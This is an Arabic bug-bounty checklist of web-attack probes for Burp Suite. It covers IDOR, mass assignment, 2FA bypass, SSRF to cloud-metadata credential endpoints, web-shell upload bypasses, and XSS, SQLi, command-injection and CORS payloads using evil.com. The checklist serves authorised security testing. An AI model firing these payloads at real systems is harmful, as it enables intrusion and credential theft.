# ⚡ قائمة الفحص السريعة الموحدة للصيد المباشر (60-Second Master Checklist)

> **كيف تستخدم هذه القائمة؟**
> افتح هذه الصفحة بجانب نافذة **Burp Suite (Repeater & Proxy)**. كلما اعترضت طلباً لنقطة نهاية، طابق المعاملات مع هذا الجدول ونفذ الفحص فوراً!

---

## 1. فحص معاملات المعرّفات (Parameters with IDs) ➡️ [[04-authorization-and-access-control/01-idor-and-bola/path-and-numeric-id-tampering|📖 دليل BOLA / IDOR]]
*(عند رؤية `id=`, `user_id=`, `account_id=`, `order=`, `doc=`, `file=`)*

- [ ] **IDOR الأساسي**: استبدل المعرف برقم مستخدم آخر (مستخدم B). هل تظهر بياناته؟
- [ ] **تغيير الـ Verb**: إذا كان `GET /api/user/102` يرجع 403، جرب `POST`, `PUT`, `DELETE`, `PATCH`.
- [ ] **تلويث المعاملات (HPP)**: أرسل المعرف مرتين: `?id=MY_ID&id=VICTIM_ID`.
- [ ] **تحويل الرقم إلى مصفوفة في JSON**: `{"id": [101, 102]}`.
- [ ] **تغيير صيغة الطلب**: من `application/json` إلى `application/xml` أو `multipart/form-data`.
- [ ] **فحص UUID**: هل يمكنك استخراج UUID الضحية من استجابة بحث عام أو منشور بروفايل عام؟

---

## 2. فحص طلبات التسجيل والدخول وتعديل الحساب (Auth & Profiles) ➡️ [[03-authentication-workflow/01-registration/role-parameter-tampering|📖 دليل التسجيل]] | [[03-authentication-workflow/03-two-factor-auth/2fa-response-status-manipulation|📖 دليل 2FA]]

- [ ] **Mass Assignment**: أضف في طلب التسجيل أو تعديل الحساب:
  ```json
  "role": "admin", "is_admin": true, "isAdmin": 1, "plan": "enterprise", "balance": 99999
  ```
- [ ] **تخطي البريد**: أضف `"is_verified": true` أو `"email_verified": true`.
- [ ] **تجاوز قفل الدخول (Brute-Force)**: أضف ترويسات تدوير الـ IP:
  ```http
  X-Forwarded-For: 127.0.0.1
  X-Real-IP: 10.0.0.1
  ```
- [ ] **تجاوز 2FA**: اعترض استجابة الـ OTP وغير `{"success": false}` إلى `{"success": true}` والرد إلى `200 OK`.
- [ ] **تسميم استعادة كلمة السر**: أضف `X-Forwarded-Host: your-collaborator.com` في طلب نسيت كلمة المرور.

---

## 3. فحص العمليات المالية وسلة الشراء (Payments & Checkout) ➡️ [[05-business-logic-and-workflows/01-financial-and-payment-logic/negative-price-and-zero-amount|📖 دليل التلاعب بالسعر]] | [[05-business-logic-and-workflows/04-race-conditions-and-concurrency/single-packet-http2-race|📖 سباق التزامن]]

- [ ] **السعر الصفري والسالب**: جرب إرسال `price: 0.00` أو `price: -100.00`.
- [ ] **الكمية السالبة**: أضف سلعة رئيسية وسلعة أخرى بكمية `-10`.
- [ ] **الفيض الحسابي (Overflow)**: جرب كمية `2147483648`.
- [ ] **تبديل العملة**: غيّر `USD` إلى `JPY` مع إبقاء الرقم ثابتاً.
- [ ] **تخطي خطوات الدفع**: بعد إنشاء السلة، انتقل فوراً لطلب الخطوة الأخيرة `/checkout/confirm` دون دفع.
- [ ] **إعادة استخدام الكوبون**: أرسل طلب تطبيق نفس كود الخصم 5 مرات متتالية.
- [ ] **الصرف المزدوج المتزامن (Race Condition)**: أرسل طلبي صرف رصيد في حزمة شبكية واحدة (Send group in parallel).

---

## 4. فحص المعاملات التي تقبل روابط (URLs & File Fetching) ➡️ [[07-server-side-vulnerabilities/01-ssrf/cloud-metadata-169-254|📖 دليل SSRF وميتاداتا السحابة]]
*(عند رؤية `url=`, `redirect=`, `image_url=`, `webhook=`, `callback=`)*

- [ ] **SSRF إلى ميتاداتا السحابة**:
  - AWS: `http://169.254.169.254/latest/meta-data/iam/security-credentials/`
  - GCP: `http://metadata.google.internal/computeMetadata/v1/`
  - بدائل Localhost: `http://127.1/`, `http://0.0.0.0/`, `http://2130706433/`
- [ ] **Blind SSRF**: ضع نطاق من Burp Collaborator وراقب اتصالات DNS/HTTP.
- [ ] **Open Redirect**: جرب `//evil.com`, `https://target.com@evil.com`.

---

## 5. فحص نماذج رفع الملفات (File Uploads) ➡️ [[07-server-side-vulnerabilities/03-file-upload-and-traversal/extension-and-mime-bypasses|📖 دليل تجاوز فلاتر رفع الملفات]]

- [ ] **رفع شل مباشر**: سمِّ الملف `shell.php` أو `shell.phtml` مع تغيير `Content-Type: image/jpeg`.
- [ ] **الامتدادات المزدوجة والتخطي**: `shell.php.jpg`, `shell.php%00.jpg`, `shell.pHp`.
- [ ] **تخطي المسار في اسم الملف**: سمِّ الملف `../../../../var/www/html/shell.php`.
- [ ] **حقن SVG XSS**: ارفع ملف `.svg` يحتوي على `<script>alert(1)</script>`.

---

## 6. فحص نصوص الإدخال وحقول البحث (Input Reflection) ➡️ [[08-client-side-vulnerabilities/01-xss/reflected-xss-methodology|📖 دليل XSS]] | [[07-server-side-vulnerabilities/02-sql-and-nosql-injection/union-and-error-based-sqli|📖 دليل SQL Injection]]

- [ ] **فحص الرموز الخاصة**: احقن `'"<>&;` وافحص أي الرموز مرت في الكود المصدري بدون تحويل.
- [ ] **حمولات XSS السريعة**:
  - `<svg onload=alert(1)>`
  - `"><img src=x onerror=alert(1)>`
  - `"><script>alert(1)</script>`
- [ ] **حقن SSTI**: احقن `{{7*7}}` أو `${7*7}`. إذا ظهرت `49` فالسيرفر مصاب بحقن قوالب!
- [ ] **حقن أوامر النظام**: احقن `; id` أو `| id` أو `$(id)`.
- [ ] **حقن SQLi**: احقن `'` أو `"` لمشاهدة خطأ السيرفر، أو `' OR sleep(10)-- -` لفحص التأخير الزمني.

---

## 7. فحص الترويسات وإعدادات البروكسي (Headers & Edge) ➡️ [[02-edge-and-infrastructure/01-reverse-proxy-hop-by-hop-headers|📖 دليل Hop-by-Hop]] | [[02-edge-and-infrastructure/02-web-cache-poisoning|📖 دليل تسميم الكاش]]

- [ ] **Hop-by-Hop Header**: أضف `Connection: close, X-Forwarded-For` للالتفاف على فلاتر WAF.
- [ ] **CORS Misconfiguration**: أضف `Origin: https://evil.com` أو `Origin: null`. هل تعود الاستجابة بـ `Access-Control-Allow-Credentials: true`؟
- [ ] **Web Cache Deception**: أضف `/test.css` إلى نهاية مسار إعدادات الحساب الشخصي. هل يظهر رد `200 OK` مع كاش عام لبياناتك؟
